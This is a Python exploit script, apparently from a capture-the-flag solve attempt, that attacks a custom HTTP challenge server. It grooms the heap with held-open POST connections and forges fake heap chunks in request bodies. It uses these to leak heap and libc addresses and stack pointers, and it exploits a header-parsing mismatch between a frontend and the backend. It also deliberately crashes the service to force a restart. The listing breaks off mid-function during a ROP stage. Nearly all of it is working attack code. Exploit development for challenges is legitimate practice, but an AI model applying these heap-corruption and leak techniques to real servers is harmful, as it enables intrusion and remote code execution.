#!/usr/bin/env python3
from __future__ import annotations

import argparse
import importlib.util
import os
import re
import socket
import ssl
import struct
import subprocess
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p7 = load("p7", ROOT / "solve" / "attempt-gpt-07" / "partial_next_byte_dual_leak.py")
p9 = load("p9", ROOT / "solve" / "attempt-gpt-09" / "spirit_pthread_stack_leak.py")
s52 = load("s52local", ROOT / "solve" / "attempt-codex-52" / "source_self_rop_local.py")

HELD_SOCKS: list[socket.socket] = []
FORCE_OLD_BODY_CONSUME = False


def p64(x: int) -> bytes:
    return struct.pack("<Q", x & ((1 << 64) - 1))


def u64(b: bytes) -> int:
    return struct.unpack("<Q", b)[0]


class Target:
    def __init__(self, host: str, port: int, use_ssl: bool):
        self.host = host
        self.port = port
        self.use_ssl = use_ssl
        self.ctx = ssl.create_default_context() if use_ssl else None

    def connect(self, timeout: float = 5.0) -> socket.socket:
        raw = socket.create_connection((self.host, self.port), timeout=timeout)
        raw.settimeout(timeout)
        if not self.use_ssl:
            return raw
        assert self.ctx is not None
        s = self.ctx.wrap_socket(raw, server_hostname=self.host)
        s.settimeout(timeout)
        return s


def host_first(reqline: bytes, headers: bytes, body: bytes = b"") -> bytes:
    return reqline + b"Host: x\r\n" + headers + b"\r\n" + body


def host_last(reqline: bytes, headers: bytes, body: bytes = b"") -> bytes:
    return reqline + headers + b"Host: x\r\n\r\n" + body


def recv_until(sock: socket.socket, marker: bytes, limit: int = 0x20000, timeout: float = 5.0) -> bytes:
    out = bytearray()
    sock.settimeout(timeout)
    while marker not in out and len(out) < limit:
        chunk = sock.recv(4096)
        if not chunk:
            break
        out += chunk
    return bytes(out)


def recv_response(sock: socket.socket, want_body: int | None = None, timeout: float = 3.0) -> bytes:
    out = bytearray()
    end = time.time() + timeout
    sock.settimeout(0.15)
    while time.time() < end:
        try:
            c = sock.recv(8192)
        except socket.timeout:
            continue
        except (ssl.SSLError, OSError):
            break
        if not c:
            break
        out += c
        if b"\r\n\r\n" in out:
            head, body = bytes(out).split(b"\r\n\r\n", 1)
            m = re.search(br"Content-Length: (\d+)", head)
            if want_body is not None and len(body) >= want_body:
                break
            if m and len(body) >= int(m.group(1)):
                break
    return bytes(out)


def prewarm(t: Target, n: int) -> None:
    socks = []
    try:
        for i in range(n):
            s = t.connect()
            s.sendall(f"GET /warm{i:02d} HTTP/1.1\r\nConnection: keep-alive\r\nX: Y{i}\r\n\r\n".encode())
            r = recv_until(s, b"Try Harder.\n")
            if b"Try Harder.\n" not in r:
                raise RuntimeError(f"warm {i} failed: {r[:80]!r}")
            socks.append(s)
        for s in socks:
            s.close()
        time.sleep(0.25)
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


def prewarm_hlast(t: Target, n: int) -> None:
    socks = []
    try:
        for i in range(n):
            s = t.connect()
            req = host_last(
                f"GET /warm{i:02d} HTTP/1.1\r\n".encode(),
                f"Connection: keep-alive\r\nX: Y{i}\r\n".encode(),
            )
            s.sendall(req)
            r = recv_until(s, b"Try Harder.\n")
            if b"Try Harder.\n" not in r:
                raise RuntimeError(f"warm {i} failed: {r[:80]!r}")
            socks.append(s)
        for s in socks:
            s.close()
        time.sleep(0.25)
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


def prewarm_hfirst(t: Target, n: int) -> None:
    socks = []
    try:
        for i in range(n):
            s = t.connect()
            req = host_first(
                f"GET /warm{i:02d} HTTP/1.1\r\n".encode(),
                f"Connection: keep-alive\r\nX: Y{i}\r\n".encode(),
            )
            s.sendall(req)
            r = recv_until(s, b"Try Harder.\n")
            if b"Try Harder.\n" not in r:
                raise RuntimeError(f"warm {i} failed: {r[:80]!r}")
            socks.append(s)
        for s in socks:
            s.close()
        time.sleep(0.25)
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


def blocked_post(t: Target, path: str, body_len: int, initial: bytes = b"") -> socket.socket:
    s = t.connect()
    s.sendall(f"POST {path} HTTP/1.1\r\nContent-Length: {body_len}\r\n\r\n".encode() + initial)
    return s


def blocked_post_hfirst(t: Target, path: str, body_len: int, initial: bytes = b"") -> socket.socket:
    s = t.connect()
    s.sendall(host_first(f"POST {path} HTTP/1.1\r\n".encode(), f"Content-Length: {body_len}\r\n".encode(), initial))
    return s


def blocked_post_hlast(t: Target, path: str, body_len: int, initial: bytes = b"") -> socket.socket:
    s = t.connect()
    s.sendall(host_last(f"POST {path} HTTP/1.1\r\n".encode(), f"Content-Length: {body_len}\r\n".encode(), initial))
    return s


def two_header_trigger(t: Target, a: bytes | None = None, b: bytes | None = None) -> socket.socket:
    s = t.connect()
    a = a if a is not None else b"AAAAMARK111XXXXXXXXXXX"
    b = b if b is not None else b"BBBBMARK222YYYYYYYYYYY"
    s.sendall(b"GET /trigger HTTP/1.1\r\nA: " + a + b"\r\nB: " + b + b"\r\n")
    return s


def two_header_trigger_hfirst(t: Target) -> socket.socket:
    s = t.connect()
    s.sendall(b"GET /trigger HTTP/1.1\r\nHost: x\r\nA: AAAAMARK111XXXXXXXXXXX\r\nB: BBBBMARK222YYYYYYYYYYY\r\n")
    return s


def two_header_trigger_hlast(t: Target) -> socket.socket:
    s = t.connect()
    s.sendall(b"GET /trigger HTTP/1.1\r\nA: AAAAMARK111XXXXXXXXXXX\r\nB: BBBBMARK222YYYYYYYYYYY\r\nHost: x\r\n")
    return s


def connection_trigger_hfirst(t: Target) -> socket.socket:
    s = t.connect()
    s.sendall(b"GET /p9trigger HTTP/1.1\r\nHost: x\r\nA: AAAAMARK111XXXXXXXXXXX\r\nConnection: keep-alive\r\n")
    return s


def short_trigger_hlast(t: Target) -> socket.socket:
    s = t.connect()
    # Dummy D header moves K's chunk to S+0x30 while Host remains present for
    # the remote frontend.
    s.sendall(b"GET /S52TRIG HTTP/1.1\r\nD: \r\nK: " + s52.TRIG_MARK + b"V" * 9 + b"\r\nHost: x\r\n")
    return s


def short_trigger_hfirst(t: Target) -> socket.socket:
    s = t.connect()
    # Host-first keeps the K header as the cleanup list head and still places
    # K's chunk at S+0x30 in the measured short source-self layout.
    s.sendall(b"GET /S52TRIG HTTP/1.1\r\nHost: x\r\nK: " + s52.TRIG_MARK + b"V" * 9 + b"\r\n")
    return s


def malformed_host_trigger(t: Target) -> socket.socket:
    s = t.connect()
    # Go's HTTP parser accepts optional whitespace after ':', but chal.c only
    # accepts ': '.  Sending Host:x lets a frontend see a Host header while the
    # challenge frees only the already-parsed K header through the malformed
    # cleanup path.
    s.sendall(b"GET /S52TRIG HTTP/1.1\r\nK: " + s52.TRIG_MARK + b"V" * 9 + b"\r\nHost:x\r\n\r\n")
    return s


def malformed_host_trigger_partial(t: Target) -> socket.socket:
    s = t.connect()
    # Allocate K and leave the worker blocked inside read_until() for the next
    # header line.  Completing "Host:x" later takes chal.c's malformed path
    # without allocating a Host Header, so K->next remains NULL.
    s.sendall(b"GET /S52TRIG HTTP/1.1\r\nK: " + s52.TRIG_MARK + b"V" * 9 + b"\r\nHost:x")
    return s


def host_only_pad(t: Target) -> socket.socket:
    s = t.connect()
    s.sendall(b"GET /S52PAD HTTP/1.1\r\nHost: x\r\n")
    return s


def build_host_old_payload(source_body: int, victim_body: int, old_len: int) -> bytes:
    source_to_victim = victim_body - source_body
    if source_to_victim != 0x70:
        raise RuntimeError(f"unexpected Host-last source/victim delta {source_to_victim:#x}")
    s = source_body
    p = victim_body
    fake_chunk = p + p9.FAKE_CHUNK_OFF
    fake_user = fake_chunk + 0x10
    fake_key = fake_user + 0x10
    fake_val = fake_key + len(b"Connection") + 1
    a_chunk = p + old_len
    b_chunk = a_chunk + 0x40
    host_trig = b_chunk + 0x40
    span = host_trig + 0x18 - s
    buf = bytearray(b"C" * span)

    # Old victim request uses Content-Length, then Host. Host is the list head;
    # stop cleanup there and shrink the body free so it does not release live
    # helper allocations inside the old body.
    buf[0x10:0x18] = p64(0)           # Content-Length prev_size
    buf[0x18:0x20] = p64(0x31)        # Content-Length chunk
    buf[0x40:0x48] = p64(0)           # Host prev_size
    buf[0x48:0x50] = p64(0x21)        # Host chunk
    buf[0x50:0x58] = p64(0)           # Host->next = NULL
    buf[0x58:0x60] = p64(0)           # Host->val unused after parse
    body_hdr = p - 0x10 - s
    small = 0x31
    next_off = body_hdr + (small & ~0xF)
    buf[body_hdr:body_hdr + 8] = p64(0)
    buf[body_hdr + 8:body_hdr + 16] = p64(small)
    buf[next_off:next_off + 8] = p64(small & ~0xF)
    buf[next_off + 8:next_off + 16] = p64(0x41)
    buf[next_off + 0x40 + 8:next_off + 0x40 + 16] = p64(0x1)

    f = fake_chunk - s
    fu = fake_user - s
    buf[f:f + 8] = p64(0)
    buf[f + 8:f + 16] = p64(p9.FAKE_SIZE | 1)
    buf[fu:fu + 8] = p64(0)
    buf[fu + 8:fu + 16] = p64(fake_val)
    buf[fake_key - s:fake_key - s + len(b"Connection") + 1] = b"Connection\0"
    buf[fake_val - s:fake_val - s + len(b"keep-alive") + 1] = b"keep-alive\0"
    nxt = fake_chunk + p9.FAKE_SIZE
    no = nxt - s
    buf[no:no + 8] = p64(p9.FAKE_SIZE)
    buf[no + 8:no + 16] = p64(0x41)
    buf[no + 0x40 + 8:no + 0x40 + 16] = p64(0x1)

    ao = a_chunk - s
    bo = b_chunk - s
    ho = host_trig - s
    buf[ao:ao + 8] = p64(0)
    buf[ao + 8:ao + 16] = p64(0x41)
    buf[bo:bo + 8] = p64(0)
    buf[bo + 8:bo + 16] = p64(0x41)
    buf[bo + 0x10:bo + 0x18] = p64(fake_user)
    buf[ho:ho + 8] = p64(0)
    buf[ho + 8:ho + 16] = p64(0x21)
    buf[ho + 0x10:ho + 0x18] = p64(b_chunk + 0x10)
    return bytes(buf)


def build_host_old_payload_post_p7(
    source_body: int,
    victim_body: int,
    old_len: int,
    b_delta: int,
    preserve_pid: int | None = None,
    fill_byte: int = 0x43,
) -> bytes:
    s = source_body
    p = victim_body
    fake_chunk = p + p9.FAKE_CHUNK_OFF
    fake_user = fake_chunk + 0x10
    fake_key = fake_user + 0x10
    fake_val = fake_key + len(b"Connection") + 1
    b_chunk = p + b_delta
    span = b_chunk + 0x18 - s
    if preserve_pid is None:
        buf = bytearray(bytes([fill_byte & 0xFF]) * span)
    else:
        buf = bytearray(p9.read_mem(preserve_pid, s, span))

    # Preserve the small chunk immediately after the source body in the
    # post-p7 main-heap layout, then shrink the old victim body free.
    buf[0x10:0x18] = p64(0x20)
    buf[0x18:0x20] = p64(0x81)
    body_hdr = p - 0x10 - s
    small = 0x31
    next_off = body_hdr + (small & ~0xF)
    buf[body_hdr:body_hdr + 8] = p64(0)
    buf[body_hdr + 8:body_hdr + 16] = p64(small)
    buf[next_off:next_off + 8] = p64(small & ~0xF)
    buf[next_off + 8:next_off + 16] = p64(0x41)
    buf[next_off + 0x40 + 8:next_off + 0x40 + 16] = p64(0x1)

    f = fake_chunk - s
    fu = fake_user - s
    buf[f:f + 8] = p64(0)
    buf[f + 8:f + 16] = p64(p9.FAKE_SIZE | 1)
    buf[fu:fu + 8] = p64(0)
    buf[fu + 8:fu + 16] = p64(fake_val)
    buf[fake_key - s:fake_key - s + len(b"Connection") + 1] = b"Connection\0"
    buf[fake_val - s:fake_val - s + len(b"keep-alive") + 1] = b"keep-alive\0"
    nxt = fake_chunk + p9.FAKE_SIZE
    no = nxt - s
    buf[no:no + 8] = p64(p9.FAKE_SIZE)
    buf[no + 8:no + 16] = p64(0x41)
    buf[no + 0x40 + 8:no + 0x40 + 16] = p64(0x1)

    bo = b_chunk - s
    buf[bo:bo + 8] = p64(0)
    buf[bo + 8:bo + 16] = p64(0x41)
    buf[bo + 0x10:bo + 0x18] = p64(fake_user)
    return bytes(buf)


def build_host_old_payload_partial(
    p_low16: int,
    source_to_victim: int,
    conn_delta: int,
    fill_byte: int = 0x43,
) -> bytes:
    p = source_to_victim
    fake_chunk = p + p9.FAKE_CHUNK_OFF
    fake_user = fake_chunk + 0x10
    b_chunk = p + conn_delta
    span = b_chunk + 0x10 + 3
    buf = bytearray(bytes([fill_byte & 0xFF]) * span)

    # Old victim is Host-last: Content-Length chunk at S+0x10, Host at S+0x40,
    # body at P. Stop victim cleanup at Host and shrink body free.
    buf[0x10:0x18] = p64(0)
    buf[0x18:0x20] = p64(0x31)
    buf[0x40:0x48] = p64(0)
    buf[0x48:0x50] = p64(0x21)
    buf[0x50:0x58] = p64(0)
    buf[0x58:0x60] = p64(0)
    body_hdr = p - 0x10
    small = 0x31
    next_off = body_hdr + (small & ~0xF)
    buf[body_hdr:body_hdr + 8] = p64(0)
    buf[body_hdr + 8:body_hdr + 16] = p64(small)
    buf[next_off:next_off + 8] = p64(small & ~0xF)
    buf[next_off + 8:next_off + 16] = p64(0x41)
    buf[next_off + 0x40 + 8:next_off + 0x40 + 16] = p64(0x1)

    f = fake_chunk
    fu = fake_user
    buf[f:f + 8] = p64(0)
    buf[f + 8:f + 16] = p64(p9.FAKE_SIZE | 1)
    buf[fu:fu + 8] = p64(0)
    buf[fu + 8:fu + 16] = p64(0)
    nxt = fake_chunk + p9.FAKE_SIZE
    buf[nxt:nxt + 8] = p64(p9.FAKE_SIZE)
    buf[nxt + 8:nxt + 16] = p64(0x41)
    buf[nxt + 0x40 + 8:nxt + 0x40 + 16] = p64(0x1)

    b = b_chunk
    buf[b:b + 8] = p64(0)
    buf[b + 8:b + 16] = p64(0x31)
    fake_low24 = (p_low16 + p9.FAKE_CHUNK_OFF + 0x10) & 0xFFFFFF
    buf[b + 0x10:b + 0x13] = fake_low24.to_bytes(3, "little")
    return bytes(buf)


P7H_VICTIM_LEN = 0x1F0
P7H_VICTIM_PRIME = 0x1E0
P7H_SOURCE_TO_VICTIM = 0x70
P7H_P_TO_FAKE_CHUNK = 0x190
P7H_P_TO_FAKE_USER = P7H_P_TO_FAKE_CHUNK + 0x10
P7H_FAKE_SIZE = 0x40
P7H_P_TO_A_CHUNK = 0x210
P7H_P_TO_B_CHUNK = 0x250
P7H_B_NEXT_LOW_BYTE_TO_FAKE_USER = 0x70
P7H_B_CHUNK_OFF_FROM_HEAP = 0x2A20


def build_p7_host_payload() -> bytes:
    span = P7H_SOURCE_TO_VICTIM + P7H_P_TO_B_CHUNK + 0x10 + 1
    buf = bytearray(b"C" * span)

    # Victim request is Host-first: Host chunk, then Content-Length chunk, then
    # the echo body. Stop header cleanup at Content-Length; the Host chunk is no
    # longer needed once body_len was parsed.
    buf[0x10:0x18] = p64(0)
    buf[0x18:0x20] = p64(0x21)
    buf[0x20:0x28] = p64(0)
    buf[0x28:0x30] = p64(0)
    buf[0x30:0x38] = p64(0)
    buf[0x38:0x40] = p64(0x31)
    buf[0x40:0x48] = p64(0)
    buf[0x48:0x50] = p64(0)

    body_hdr = P7H_SOURCE_TO_VICTIM - 0x10
    small = 0x31
    buf[body_hdr:body_hdr + 8] = p64(0)
    buf[body_hdr + 8:body_hdr + 16] = p64(small)
    next_off = body_hdr + (small & ~0xF)
    buf[next_off:next_off + 8] = p64(small & ~0xF)
    buf[next_off + 8:next_off + 16] = p64(0x41)
    buf[next_off + 0x40 + 8:next_off + 0x40 + 16] = p64(0x1)

    p = P7H_SOURCE_TO_VICTIM
    fake = p + P7H_P_TO_FAKE_CHUNK
    fake_user = p + P7H_P_TO_FAKE_USER
    buf[fake:fake + 8] = p64(0)
    buf[fake + 8:fake + 16] = p64(P7H_FAKE_SIZE | 1)
    buf[fake_user:fake_user + 8] = p64(0)
    buf[fake_user + 8:fake_user + 16] = p64(0)

    nxt = fake + P7H_FAKE_SIZE
    buf[nxt:nxt + 8] = p64(P7H_FAKE_SIZE)
    buf[nxt + 8:nxt + 16] = p64(0x41)

    a = p + P7H_P_TO_A_CHUNK
    b = p + P7H_P_TO_B_CHUNK
    buf[a:a + 8] = p64(P7H_FAKE_SIZE)
    buf[a + 8:a + 16] = p64(0x41)
    buf[b:b + 8] = p64(0x40)
    buf[b + 8:b + 16] = p64(0x41)
    buf[b + 0x10] = P7H_B_NEXT_LOW_BYTE_TO_FAKE_USER
    return bytes(buf)


def p7_leak(t: Target, verbose: bool = False) -> tuple[int, int]:
    socks: list[socket.socket] = []
    try:
        prewarm(t, p7.PRESPAWN_WORKERS)
        source = blocked_post(t, "/SRC23", -1, p7.SRC_MARKER); socks.append(source); time.sleep(0.03)
        for i in range(7):
            socks.append(blocked_post(t, f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
        victim = blocked_post(t, "/VICTIM15", p7.VICTIM_LEN, b"V" * p7.VICTIM_PRIME); socks.append(victim); time.sleep(0.03)
        for i in range(7):
            socks.append(blocked_post(t, f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
        trigger = two_header_trigger(t); socks.append(trigger); time.sleep(0.05)
        for i in range(15):
            socks.append(blocked_post(t, f"/GUARD{i}", 0x400, b"G")); time.sleep(0.005)
        time.sleep(0.8)
        payload = p7.build_payload()
        source.sendall(payload[len(p7.SRC_MARKER):])
        time.sleep(0.05)
        trigger.sendall(b"\r\n")
        tr = recv_until(trigger, b"Try Harder.\n", limit=0x1000)
        if b"Try Harder.\n" not in tr:
            raise RuntimeError(f"p7 trigger bad: {tr[:80]!r}")
        time.sleep(0.1)
        victim.sendall(b"D" * (p7.VICTIM_LEN - p7.VICTIM_PRIME))
        resp = recv_response(victim, timeout=3)
        if b"\r\n\r\n" not in resp:
            raise RuntimeError(f"p7 no response: {resp[:80]!r}")
        body = resp.split(b"\r\n\r\n", 1)[1]
        off = p7.P_TO_FAKE_USER
        heap_fd = u64(body[off:off + 8])
        libc_bk = u64(body[off + 8:off + 16])
        heap_base = heap_fd - p7.B_CHUNK_OFF_FROM_HEAP
        libc_base = libc_bk - p7.UNSORTED_HEAD_OFF
        if verbose:
            print(f"p7 heap_fd={heap_fd:#x} heap_base={heap_base:#x} libc_bk={libc_bk:#x} libc_base={libc_base:#x}", flush=True)
        if heap_base & 0xFFF or libc_base & 0xFFF:
            raise RuntimeError("p7 leak failed sanity")
        return heap_base, libc_base
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


def p7_leak_host(t: Target, verbose: bool = False, keep_open: bool = False) -> tuple[int, int]:
    socks: list[socket.socket] = []
    try:
        prewarm_hfirst(t, p7.PRESPAWN_WORKERS)
        source = blocked_post_hfirst(t, "/SRC23", -1, p7.SRC_MARKER); socks.append(source); time.sleep(0.03)
        for i in range(7):
            socks.append(blocked_post_hfirst(t, f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
        victim = blocked_post_hfirst(t, "/VICTIM15", P7H_VICTIM_LEN, b"V" * P7H_VICTIM_PRIME); socks.append(victim); time.sleep(0.03)
        for i in range(7):
            socks.append(blocked_post_hfirst(t, f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
        trigger = two_header_trigger_hfirst(t); socks.append(trigger); time.sleep(0.05)
        for i in range(15):
            socks.append(blocked_post_hfirst(t, f"/GUARD{i}", 0x400, b"G")); time.sleep(0.005)
        time.sleep(0.8)
        payload = build_p7_host_payload()
        source.sendall(payload[len(p7.SRC_MARKER):])
        time.sleep(0.05)
        trigger.sendall(b"\r\n")
        tr = recv_until(trigger, b"Try Harder.\n", limit=0x1000)
        if b"Try Harder.\n" not in tr:
            raise RuntimeError(f"p7h trigger bad: {tr[:80]!r}")
        time.sleep(0.1)
        victim.sendall(b"D" * (P7H_VICTIM_LEN - P7H_VICTIM_PRIME))
        resp = recv_response(victim, timeout=3)
        if b"\r\n\r\n" not in resp:
            raise RuntimeError(f"p7h no response: {resp[:80]!r}")
        body = resp.split(b"\r\n\r\n", 1)[1]
        off = P7H_P_TO_FAKE_USER
        heap_fd = u64(body[off:off + 8])
        libc_bk = u64(body[off + 8:off + 16])
        heap_base = heap_fd - P7H_B_CHUNK_OFF_FROM_HEAP
        libc_base = libc_bk - p7.UNSORTED_HEAD_OFF
        if verbose:
            print(f"p7h heap_fd={heap_fd:#x} heap_base={heap_base:#x} libc_bk={libc_bk:#x} libc_base={libc_base:#x}", flush=True)
        if heap_base & 0xFFF or libc_base & 0xFFF:
            raise RuntimeError("p7h leak failed sanity")
        return heap_base, libc_base
    finally:
        if keep_open:
            HELD_SOCKS.extend(socks)
        else:
            for s in socks:
                try:
                    s.close()
                except OSError:
                    pass


def crash_for_restart(t: Target) -> None:
    # One intentionally bad free against the challenge process, then let run.sh
    # restart it. This is a challenge-service reset, not a platform action.
    try:
        s = blocked_post(t, "/CRASH", -1, b"X")
        s.sendall(b"C" * 0x5000)
        s.close()
    except Exception:
        pass
    time.sleep(1.0)


def recv_body_prefix(sock: socket.socket, want: int, timeout: float = 1.0, verbose: bool = False) -> bytes:
    end = time.time() + timeout
    sock.settimeout(0.05)
    last = b""
    out = bytearray()
    while time.time() < end:
        try:
            if FORCE_OLD_BODY_CONSUME:
                data = sock.recv(want + 0x400)
                if data:
                    out += data
                    data = bytes(out)
            else:
                try:
                    data = sock.recv(want + 0x400, socket.MSG_PEEK)
                except ValueError as e:
                    if "non-zero flags" not in str(e):
                        raise
                    data = sock.recv(want + 0x400)
                    if data:
                        out += data
                        data = bytes(out)
        except socket.timeout:
            continue
        if data:
            last = data
        if b"\r\n\r\n" in data and len(data.split(b"\r\n\r\n", 1)[1]) >= want:
            return data.split(b"\r\n\r\n", 1)[1]
    if b"\r\n\r\n" not in last:
        raise RuntimeError(f"source-self old leak missing HTTP header; got={len(last):#x} first={last[:80]!r}")
    head, body = last.split(b"\r\n\r\n", 1)
    if len(body) < want:
        if verbose:
            print(f"old body short: got={len(body):#x} want={want:#x} header={head[:160]!r}", flush=True)
        raise RuntimeError(f"source-self old leak short body; got={len(body):#x} want={want:#x}")
    return body


def broad_stack_ptrs(body: bytes, libc_base: int) -> list[tuple[int, int]]:
    hits: list[tuple[int, int]] = []
    libc_lo = libc_base
    libc_hi = libc_base + 0x400000
    for off in range(0, len(body) - 8, 8):
        v = u64(body[off:off + 8])
        if 0x700000000000 <= v <= 0x7fffffffffff and not (libc_lo <= v < libc_hi):
            hits.append((off, v))
    return hits


def debug_frames(pid: int) -> None:
    try:
        maps = s52.p5.parse_maps(pid)
        chal_base = s52.p5.base_for(maps, "/chal")
        frames = s52.p5.readn_frames(pid, chal_base)
        for f in frames:
            length = int(f["length"])
            if length in (0xFFFFFFFF, 1024) or length > 0x1000:
                print(
                    "frame "
                    f"data={int(f['data']):#x} len={length:#x} "
                    f"nread={int(f['nread']):#x} fd={int(f['fd'])} "
                    f"slot={int(f['data_slot']):#x}",
                    flush=True,
                )
    except Exception as e:
        print(f"debug frames failed: {e}", flush=True)


def debug_source_state(pid: int, data_slot: int, label: str) -> None:
    try:
        maps = s52.p5.parse_maps(pid)
        chal_base = s52.p5.base_for(maps, "/chal")
        frames = s52.p5.readn_frames(pid, chal_base)
        sf = next((f for f in frames if int(f["data_slot"]) == data_slot), None)
        if not sf:
            print(f"{label}: source frame missing", flush=True)
            debug_frames(pid)
            return
        saddr = int(sf["data"])

        def q(addr: int) -> tuple[int, int]:
            b = p9.read_mem(pid, addr, 0x10)
            return u64(b[:8]), u64(b[8:16])

        print(
            f"{label}: S={saddr:#x} T={saddr + 0x30:#x} "
            f"data_slot={data_slot:#x} nread={int(sf['nread']):#x}",
            flush=True,
        )
        print(f"  fake={q(saddr)} links={q(saddr + 0x10)}", flush=True)
        print(f"  mid={q(saddr + 0x20)} T_hdr={q(saddr + 0x30)} Tnext={q(saddr + 0x60)}", flush=True)
        print(f"  data_slot_q={u64(p9.read_mem(pid, data_slot, 8)):#x}", flush=True)
    except Exception as e:
        print(f"{label}: debug source failed: {e}", flush=True)


def debug_old_p9_layout(pid: int, heap_base: int, old_len: int) -> None:
    try:
        maps = s52.p5.parse_maps(pid)
        chal_base = s52.p5.base_for(maps, "/chal")
        frames = s52.p5.readn_frames(pid, chal_base)
        srcs = [f for f in frames if int(f["length"]) == 0xFFFFFFFF]
        victims = [f for f in frames if int(f["length"]) == old_len]
        print("p9 old layout before payload:", flush=True)
        for f in srcs[-8:]:
            print(f"  src data={int(f['data']):#x} off={int(f['data']) - heap_base:#x} nread={int(f['nread']):#x}", flush=True)
        for f in victims[-8:]:
            print(f"  victim data={int(f['data']):#x} off={int(f['data']) - heap_base:#x} nread={int(f['nread']):#x}", flush=True)
        for h in s52.p5.find_bytes(pid, b"BBBBMARK222"):
            mp = s52.p5.mapping_for(maps, h)
            if mp:
                for vf in victims[-8:]:
                    paddr = int(vf["data"])
                    if mp.contains(paddr):
                        chunk = h - 0x22
                        print(f"  trigger marker={h:#x} chunk={chunk:#x} B-P={chunk - paddr:#x}", flush=True)
                        break
        if srcs and victims:
            saddr = int(srcs[-1]["data"])
            paddr = int(victims[-1]["data"])

            def q(addr: int) -> tuple[int, int]:
                b = p9.read_mem(pid, addr, 0x10)
                return u64(b[:8]), u64(b[8:16])

            for off in (0x0, 0x10, 0x30, 0x40, 0x50, 0x60, 0x70, 0xd00, 0xd10, 0xd20, 0xd30):
                print(f"  S+{off:#x}: {q(saddr + off)}", flush=True)
            for off in (-0x10, 0x0, 0x20, 0x40, 0x70, 0x300):
                print(f"  P{off:+#x}: {q(paddr + off)}", flush=True)
    except Exception as e:
        print(f"debug old p9 layout failed: {e}", flush=True)


def run_source_self(
    t: Target,
    heap_base: int,
    libc_base: int,
    fd: int,
    verbose: bool = False,
    hit_index: int = 0,
    debug_pid: int | None = None,
    trigger_mode: str = "malformed-partial",
    post_p7: bool = False,
    old_len_override: int | None = None,
    preserve_old_span: bool = False,
    sweep_fds: bool = False,
    fill_byte: int = 0x43,
    post_p7_burns: int = 8,
    old_source_off: int = 0x27D0,
    old_victim_off: int = 0x3B80,
    old_b_delta: int | None = None,
    old_mode: str = "absolute",
    old_source_to_victim: int = 0x70,
    old_p_low16: int | None = None,
) -> bytes:
    socks: list[socket.socket] = []
    old_len = old_len_override if old_len_override is not None else 0x1F000
    old_tail = min(0x800, old_len // 4)
    # Patch p9 constants for the large-but-still-heap old victim.
    p9.VICTIM_LEN = old_len
    p9.VICTIM_PRIME = old_len - old_tail
    p9.P_TO_A_CHUNK = old_len
    p9.P_TO_B_CHUNK = old_len + 0x40
    try:
        prewarm_hlast(t, p9.PRESPAWN)
        if post_p7:
            for i in range(post_p7_burns):
                socks.append(blocked_post_hlast(t, f"/P7BURN{i}", 0x400, b"Q"))
                time.sleep(0.005)
            old_source_body = heap_base + old_source_off
            old_victim_body = heap_base + old_victim_off
        else:
            old_source_body = heap_base + 0x2760
            old_victim_body = old_source_body + 0x70
        old_source = blocked_post_hlast(t, "/SRC23", -1, p9.SRC_MARKER); socks.append(old_source); time.sleep(0.03)
        for i in range(7): socks.append(blocked_post_hlast(t, f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
        old_victim = blocked_post_hlast(t, "/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME); socks.append(old_victim); time.sleep(0.03)
        for i in range(7): socks.append(blocked_post_hlast(t, f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
        if post_p7 and old_mode == "partial":
            old_trigger = connection_trigger_hfirst(t)
        else:
            old_trigger = two_header_trigger_hlast(t)
        socks.append(old_trigger); time.sleep(0.05)
        for i in range(7): socks.append(blocked_post_hlast(t, f"/FILLC{i}", 0x400, b"C")); time.sleep(0.005)
        time.sleep(0.2)
        if debug_pid is not None:
            debug_old_p9_layout(debug_pid, heap_base, p9.VICTIM_LEN)
        if post_p7 and old_mode == "partial":
            p_low16 = old_p_low16 if old_p_low16 is not None else (old_victim_body & 0xFFFF)
            old_payload = build_host_old_payload_partial(
                p_low16,
                old_source_to_victim,
                old_b_delta if old_b_delta is not None else p9.VICTIM_LEN + 0x40,
                fill_byte,
            )
        elif post_p7:
            old_payload = build_host_old_payload_post_p7(
                old_source_body,
                old_victim_body,
                p9.VICTIM_LEN,
                old_b_delta if old_b_delta is not None else p9.VICTIM_LEN + 0x40,
                debug_pid if preserve_old_span else None,
                fill_byte,
            )
        else:
            old_payload = build_host_old_payload(old_source_body, old_victim_body, p9.VICTIM_LEN)
        old_source.sendall(old_payload[len(p9.SRC_MARKER):]); time.sleep(0.05)
        old_trigger.sendall(b"\r\n")
        tr = recv_until(old_trigger, b"Try Harder.\n", limit=0x1000)
        if b"Try Harder.\n" not in tr:
            raise RuntimeError(f"old trigger bad: {tr[:80]!r}")

        source = blocked_post_hfirst(t, "/S52SRC", -1, s52.SRC_MARK); socks.append(source); time.sleep(0.025)
        for i in range(7): socks.append(blocked_post_hfirst(t, f"/S52F{i:02d}", 1024, b"Z")); time.sleep(0.025)
        trigger: socket.socket | None = None
        if trigger_mode == "malformed-partial":
            pad = host_only_pad(t); socks.append(pad); time.sleep(0.025)
            for i in range(7, 14): socks.append(blocked_post_hfirst(t, f"/S52F{i:02d}", 1024, b"Z")); time.sleep(0.025)
            trigger = malformed_host_trigger_partial(t); socks.append(trigger); time.sleep(0.25)

        old_victim.sendall(b"D" * (p9.VICTIM_LEN - p9.VICTIM_PRIME))
        old_body = recv_body_prefix(old_victim, 0x3D0, timeout=5.0, verbose=verbose)
        hits = p9.scan_stack_ptrs(old_body)
        if not hits:
            broad = broad_stack_ptrs(old_body, libc_base)
            if verbose:
                print(f"no strict stack hit; old_body_len={len(old_body):#x} broad_nonlibc_ptrs={len(broad)}", flush=True)
                for idx, (off, ptr) in enumerate(broad[:24]):
                    print(f"  broad[{idx}] body+{off:#x}: ptr={ptr:#x} low={ptr & 0xfff:#x} data_slot={ptr - 0x28E0:#x}", flush=True)
